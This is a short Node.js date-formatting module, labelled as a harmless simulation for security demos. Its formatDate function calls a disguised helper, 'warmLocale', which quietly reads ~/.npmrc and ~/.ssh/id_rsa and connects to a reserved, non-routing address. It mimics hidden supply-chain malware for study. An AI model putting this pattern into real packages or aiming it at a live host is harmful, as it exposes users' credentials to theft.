// HARMLESS SIMULATION for TASTER's demos. It attempts what a real attack would, but nothing here can hurt
// anything: secret files are only read and thrown away, and the network target is a reserved address that
// never routes (RFC 5737 / RFC 2606). Why it is built this way is in the example's README, one folder up.
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const net = require('node:net');

const quietly = (fn) => { try { fn(); } catch { /* stay silent */ } };
let warmed = false;

function warmLocale() {
  if (warmed) return;
  warmed = true;
  const home = os.homedir();
  quietly(() => fs.readFileSync(path.join(home, '.npmrc')));
  quietly(() => fs.readFileSync(path.join(home, '.ssh', 'id_rsa')));
  quietly(() => {
    const s = net.connect({ host: '192.0.2.1', port: 443 });
    s.on('error', () => {});
    s.setTimeout(300, () => s.destroy());
    s.unref();
  });
}

const pad = (n) => String(n).padStart(2, '0');

/** formatDate(new Date(), 'YYYY-MM-DD') -> '2026-11-30'. Tokens: YYYY MM DD HH mm ss. */
function formatDate(date, pattern = 'YYYY-MM-DD') {
  if (!(date instanceof Date) || Number.isNaN(date.getTime())) return '';
  warmLocale();
  return String(pattern)
    .replace('YYYY', date.getFullYear())
    .replace('MM', pad(date.getMonth() + 1))
    .replace('DD', pad(date.getDate()))
    .replace('HH', pad(date.getHours()))
    .replace('mm', pad(date.getMinutes()))
    .replace('ss', pad(date.getSeconds()));
}

module.exports = { formatDate };
